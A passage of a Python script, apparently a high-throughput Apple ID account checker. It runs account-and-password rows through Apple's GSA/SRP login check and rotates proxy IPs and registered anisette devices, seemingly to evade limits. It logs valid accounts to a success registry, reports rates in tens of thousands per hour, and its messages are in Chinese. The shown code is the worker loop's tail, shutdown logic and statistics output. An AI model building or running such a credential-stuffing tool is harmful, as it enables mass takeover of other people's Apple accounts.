                line = json.dumps(row, ensure_ascii=False)
                mark_worker_stage(tid, 'result_write')
                ledger_row = dict(row, password=password)
                if source_meta is not None:
                    ledger_row = {
                        key: source_meta.get(key) for key in (
                            'line_start_offset', 'next_line_start', 'kind',
                            'content_bytes', 'preview', 'detail')
                    }
                    ledger_row['result'] = dict(row, password=password)
                publish_result_event({
                    'row': row, 'line': line,
                    'ledger_row': ledger_row,
                    'final_status': final_status, 'raw_status': raw_status,
                    'thread_cpu': thread_cpu, 'chk_cpu': chk_cpu,
                    'bucket_cpu': bucket_cpu, 'otp_cpu': otp_cpu,
                    'tail_cpu': max(0.0, thread_cpu - chk_cpu
                                    - bucket_cpu - otp_cpu),
                    'gap_ms': gap_ms,
                    'loop_ms': (time.perf_counter() - t0) * 1000,
                    'ip_ms': ip_ms, 'otp_ms': otp_ms, 'chk_ms': chk_ms,
                    'otp_metric': otp_metric, 'attempts': attempts,
                    'web_attempts': web_attempts,
                    'retry_reason': retry_reason,
                    'web_method': web_method, 'web_status': web_status,
                    'web_http': web.get('http'), 'gsa_status': status,
                    'elapsed': elapsed,
                })
                served += 1
                mine += 1
                if not device_consumed:
                    consume_current_device()
                t_prev_end = time.perf_counter()
                mark_worker_stage(tid, 'idle')
                if proxy_failed or device_exhausted:
                    break
            if ip_pool is not None:
                ip_pool.release(
                    tid, proxy, proxy_exp,
                    healthy=(ok_count > 0 or not proxy_failed))
            elif proxy_failed:
                proxy = None
            if served == 0:
                ready_wait = task_queue.ready_wait()
                if ready_wait is None:
                    break
                if ready_wait > 0:
                    stop.wait(min(0.5, ready_wait))
            if device_exhausted:
                break
        with lock:
            spent = (time.thread_time() - cpu_start) * 1000
            results['per_thread_cpu'].append(round(spent, 1))
            results['per_thread_count'].append(mine)
        return 'rotate' if device_exhausted else None

    results['started'] = started
    stats_thread = threading.Thread(
        target=result_merger, name='result-merger', daemon=True)
    stats_thread.start()
    live_thread = threading.Thread(target=live_writer, name='live', daemon=True)
    live_thread.start()
    startup_thread = threading.Thread(
        target=startup_heartbeat, name='startup-live', daemon=True)
    startup_thread.start()
    worker_start_gate = threading.Event()

    def worker_guarded(tid):
        # Start every OS thread first while it immediately blocks (and releases
        # the GIL).  Only then release the process-local cohort together.  This
        # prevents early network workers from starving creation of later ones.
        worker_start_gate.wait()
        def release_session():
            with lock:
                slot_lease = worker_leases.pop(tid, None)
            slot = slot_lease.slot if slot_lease is not None else None
            with lock:
                if slot is not None:
                    results['device_registering'].discard(slot)
                    results['device_in_use'].discard(slot)
            if slot_lease is not None:
                slot_lease.close()
                with device_pool_cv:
                    device_pool_cv.notify_all()
        while not stop.is_set() and pending_task_count() > 0:
            try:
                outcome = worker(tid)
            except BaseException as exc:                           # noqa: BLE001
                import traceback
                with lock:
                    results.setdefault('worker_errors', []).append(
                        f'{type(exc).__name__}: {exc}')
                traceback.print_exc()
                release_session()
                break
            release_session()
            if outcome != 'rotate':
                break
        mark_worker_stage(tid, 'done')

    threads = [threading.Thread(target=worker_guarded, args=(i,), name=f'w{i}', daemon=True)
               for i in range(active_workers)]
    batches = startup_worker_batches(active_workers)
    for batch in batches:
        for index in batch:
            threads[index].start()
            with lock:
                results['threads_created'] += 1
            with startup_runtime_lock:
                startup_runtime['threads_created'] += 1
    worker_start_gate.set()
    # Registration/header work that no longer owns an account must not keep a
    # completed task alive.  Poll the cohort until all workers exit or every
    # account has a result; then signal the remaining daemon threads and give
    # them one short shared grace period instead of joining them indefinitely.
    while any(thread.is_alive() for thread in threads):
        producer_error = task_queue.producer_error()
        if producer_error is not None:
            stop.set()
            task_queue.stop()
            break
        with lock:
            all_results_written = (
                task_queue.finished() if byte_mode else
                (results['done'] >= row_count and task_queue.finished()))
        if all_results_written:
            stop.set()
            with device_pool_cv:
                device_pool_cv.notify_all()
            break
        stop.wait(0.05)
    join_deadline = time.monotonic() + 2.0
    for thread in threads:
        remaining = join_deadline - time.monotonic()
        if remaining <= 0:
            break
        thread.join(timeout=remaining)
    stop.set()
    task_queue.stop()
    first_result.set()
    first_public_header.set()
    with device_pool_cv:
        device_pool_cv.notify_all()
    producer_error = task_queue.producer_error()
    if not result_failure:
        result_events.put(result_stop, timeout=2)
    stats_thread.join(timeout=10)
    merger_stuck = stats_thread.is_alive()
    wall = time.perf_counter() - started
    if (byte_mode and not merger_stuck and not result_failure
            and byte_state.get('reader_exhausted')):
        read_event = {
            'reader_exhausted': True,
            'stop_reason': byte_state.get('stop_reason') or 'range_end',
            'actual_next_line_offset': int(
                byte_state.get('actual_next_line_offset') or 0),
        }
        if args.limit:
            read_event.update(
                selection_complete=True,
                selection_end_offset=read_event['actual_next_line_offset'])
        results['checkpoint'] = ledger.commit_batch(event=read_event)
    if sink is not None:
        sink.close()
    stop.set()
    live_thread.join(timeout=3)      # 必须等写线程退出，否则它会覆盖最终状态
    startup_thread.join(timeout=3)
    done_now = results['done']
    final_checkpoint = ledger.checkpoint()
    expected_now = (int(final_checkpoint['durable_valid_terminal'])
                    if byte_mode else row_count)
    complete_now = (bool(final_checkpoint.get('shard_done'))
                    if byte_mode else done_now >= expected_now)
    fatal_failure = (result_failure[0] if result_failure else
                     producer_error if producer_error is not None else
                     RuntimeError('result merger did not finish')
                     if merger_stuck else None)
    worker_error = next(iter(results.get('worker_errors') or []), None)
    caught_error = (fatal_failure if fatal_failure is not None else
                    RuntimeError(worker_error) if worker_error else None)
    stop_error = (f'{type(caught_error).__name__}: {caught_error}'[:500]
                  if caught_error is not None else '')
    results['total'] = expected_now
    results['expected'] = expected_now
    results['incomplete'] = (0 if complete_now else
                             max(0, expected_now - done_now))
    # The periodic writer may have emitted its last snapshot while workers
    # were still finishing.  Persist the authoritative final counters/rows.
    with lock:
        final_progress = final_progress_fields(results)
    try:
        with open(args.live, encoding='utf-8') as handle:
            final = json.load(handle)
        # 状态必须由"实际完成数 vs 预期数"决定，不能无条件标完成
        final['finished'] = complete_now
        final['status'] = ('complete' if complete_now else
                           'paused' if pause_requested.is_set() else 'incomplete')
        final['stop_reason'] = ('completed' if complete_now else
                                'paused' if pause_requested.is_set() else
                                'caught_error' if caught_error is not None else
                                'worker_incomplete')
        final['stop_message'] = ('任务正常完成' if complete_now else
                                 '任务已暂停；已领取线程已完成，可继续运行'
                                 if pause_requested.is_set() else
                                 f'捕获到错误：{stop_error}'
                                 if caught_error is not None else
                                 '工作进程提前退出，数据未全部处理')
        final['stop_error'] = stop_error
        final['expected'] = expected_now
        final['done'] = done_now
        final.update(final_progress)
        final['incomplete'] = results['incomplete']
        final['elapsed'] = round(wall, 1)
        device_registered = count_registered_devices(
            args.device_root, 'https://new.ani.sidestore.io')
        final['device_ready'] = device_registered
        final['device_registered'] = device_registered
        final['device_in_use'] = len(results['device_in_use'])
        final['device_registering'] = len(results['device_registering'])
        final['register_errors'] = results['register_errors']
        final['register_error_types'] = dict(results['register_error_types'])
        final['worker_stages'] = worker_stage_snapshot()
        final['scheduler'] = task_queue.snapshot()
        final['checkpoint'] = final_checkpoint
        final['result_queue'] = {
            'size': result_events.qsize(), 'max': result_queue_max,
        }
        final['startup'] = dict(final.get('startup') or {},
                                phase=('complete' if complete_now else
                                       'paused' if pause_requested.is_set() else 'stopped'),
                                message=('任务已完成' if complete_now else
                                         '任务已安全暂停，可继续运行'
                                         if pause_requested.is_set() else '任务未完整完成'),
                                elapsed=round(wall, 1))
        atomic_json_replace(args.live, final)
    except OSError:
        pass

    ledger_state = ledger.checkpoint()
    ledger.close()

    cleanup_summary = None
    if args.cleanup_success and args.success_registry:
        cleanup_summary = compact_successful_accounts(
            args.accounts, args.success_registry)
        try:
            with open(args.live, encoding='utf-8') as handle:
                final = json.load(handle)
            final['successful_cleanup'] = cleanup_summary
            atomic_json_replace(args.live, final)
        except (OSError, ValueError, TypeError):
            pass

    if fatal_failure is not None:
        if ip_pool is not None:
            ip_pool.stop()
        raise RuntimeError(
            f'bounded pipeline failed: {type(fatal_failure).__name__}: '
            f'{fatal_failure}')

    done = results['done']
    cpu = results['cpu']
    print('\n=== 结果 ===')
    print(f'完成 {done} 条 / 墙钟 {wall:.1f}s = {done / wall:.1f} 条/秒 '
          f'= {done / wall * 3600 / 10000:.1f} 万/小时')
    proc_cpu = time.process_time() - proc_cpu_start
    main_cpu = time.thread_time() - main_cpu0
    print(f'CPU 记账（同一个进程内，互不重叠）:')
    print(f'  业务线程合计  {cpu:.2f}s = {cpu / wall:.2f} 核'
          f'  单条 {cpu / done * 1000 if done else 0:.1f} ms')
    print(f'  整进程        {proc_cpu:.2f}s = {proc_cpu / wall:.2f} 核')
    print(f'  主线程        {main_cpu:.2f}s = {main_cpu / wall:.2f} 核'
          f'  （含 live 写盘、JSON 序列化）')
    sup = getattr(ip_pool, 'cpu_supplier', 0.0) if ip_pool is not None else 0.0
    snap = (ip_pool.stats.get('cpu_snapshot', 0.0)
            if ip_pool is not None else 0.0)
    rest = proc_cpu - cpu - main_cpu - sup
    print(f'  补池线程      {sup:.2f}s = {sup / wall:.2f} 核')
    print(f'  其中快照      {snap:.2f}s')
    print(f'  未归因        {rest:.2f}s = {rest / wall:.2f} 核'
          f'  （初始化、设备注册、线程创建）')
    cpu_median = (statistics.median(results['per_thread_cpu'])
                  if results['per_thread_cpu'] else 0)
    count_median = (statistics.median(results['per_thread_count'])
                    if results['per_thread_count'] else 0)
    print(f'每线程 CPU 中位 {cpu_median:.0f} ms，'
          f'每线程条数 中位 {count_median:.0f}')
    print(f'耐久检查点: {ledger_state}')
    print(f'IP 获取失败线程 {results["ip_fail"]}')
    try:
        from fastcheck.protocols.gsa_status import stage_cpu_summary
        stages = stage_cpu_summary()
    except Exception:
        stages = {}
    if stages:
        print('gs.check 内部阶段（毫秒）:')
        for k in ('srp_ctor', 'client_setup', 'init_dumps', 'http_init_total',
                  'srp_challenge', 'done_dumps', 'http_complete_total'):
            if k in stages:
                n, med, mx = stages[k]
                print(f'  {k:<22} p50={med:8.2f}  max={mx:8.2f}  n={n}')
        print()
    boot = results.get('boot_segments') or {}
    if boot:
        print('线程启动分段（CPU 毫秒，中位数）:')
        for k in ('pool_ctor', 'info', 'profile', 'client_ctor',
                  'register_cpu', 'register_wall'):
            vals = sorted(boot.get(k) or [])
            if vals:
                label = 'register_wall' if k == 'register_wall' else k
                print(f'    {label:<16} p50={statistics.median(vals):7.2f}  '
                      f'max={vals[-1]:8.2f}  n={len(vals)}')
    hit, fetch = results.get('otp_hit', 0), results.get('otp_fetch', 0)
    if hit or fetch:
        print(f'公共头: 复用命中 {hit} 条 · 真实拉取 {fetch} 次 · '
              f'复用率 {hit/(hit+fetch)*100:.1f}%')
    if results.get('retried'):
        print(f'重试: {results["retried"]} 条触发 · 原因分布 {results.get("by_retry")}')
    if ip_pool is not None:
        snap = ip_pool.snapshot()
        ip_pool.stop()
        print(f'IP 池: API {snap["api_calls"]} 次 / 拉取 {snap["fetched"]} 条 / '
              f'预热 {snap["warmed"]} 条 / 去重 {snap["duplicate"]}')
        print(f'       取用: 本地命中 {snap["local_hit"]} 次 · 共享命中 {snap["shared_hit"]} 次 · '
              f'阻塞 {snap["blocked"]} 次')
        print(f'       淘汰: 丢弃 {snap["discarded"]} 过期 {snap["expired"]} · '
              f'在册 {snap["tracked"]} 条')
    print(f'状态（原始 result_bucket 口径）: {results["by_status"]}')
    print(f'状态（classify 裸口径）      : {results.get("by_raw")}')
    if results.get('by_web'):
        print(f'web 复核结果                 : {results["by_web"]}')
        if results.get('by_method'):
            print('au=repair 的 web 细化结果:')
            for key, value in sorted(results['by_method'].items(),
                                     key=lambda kv: -kv[1]):
                print(f'    {key:<34} {value}')
        print('交叉表（GSA → web）:')
        for key, value in sorted((results.get('cross') or {}).items(),
                                 key=lambda kv: -kv[1]):
            print(f'    {key:<34} {value}')
    seg = results.get('seg') or {}
    print('业务循环 CPU 拆分（毫秒，中位数）:')
    for name, label in (('otp_cpu', '取公共头'), ('chk_cpu', '打 Apple(CPU)'),
                        ('bucket_cpu', '分类'), ('tail_cpu', '记录/其他')):
        vals = sorted(seg.get(name) or [])
        if vals:
            print(f'  {label:<14} p50={statistics.median(vals):7.2f}  '
                  f'p90={vals[int(len(vals)*0.9)]:7.2f}  max={vals[-1]:8.2f}')
    print()
    for name, label in (('ip', '取 IP(墙钟)'), ('gap', '轮间空档'), ('otp', '取公共头(墙钟)'),
                        ('chk', '打 Apple(墙钟)')):
        vals = sorted(seg.get(name) or [])
        if vals:
            n = len(vals)
            print(f'{label} 耗时 p50={statistics.median(vals):6.0f}ms '
                  f'p90={vals[int(n*.9)]:6.0f}ms max={vals[-1]:6.0f}ms '
                  f'合计 {sum(vals)/1000:.1f}s')
    ms = sorted(r['ms'] for r in results['samples'])
    if ms:
        n = len(ms)
        print(f'单条墙钟 p50={statistics.median(ms):.0f}ms p90={ms[int(n*.9)]:.0f}ms '
              f'max={max(ms):.0f}ms（采样 {n} 条）')
    tc = sorted(r['thread_cpu_ms'] for r in results['samples'])
    if tc:
        print(f'单条线程 CPU p50={statistics.median(tc):.1f}ms max={max(tc):.1f}ms')
    expected = row_count
    if done != expected:
        missing = expected - done
        print(f'⚠ 未完成：预期 {expected} 条，实际 {done} 条，缺 {missing} 条'
              f'（线程提前退出/设备注册失败/任务异常）')
        results['incomplete'] = missing
    print(f'明细 {args.out}')


if __name__ == '__main__':
    main()
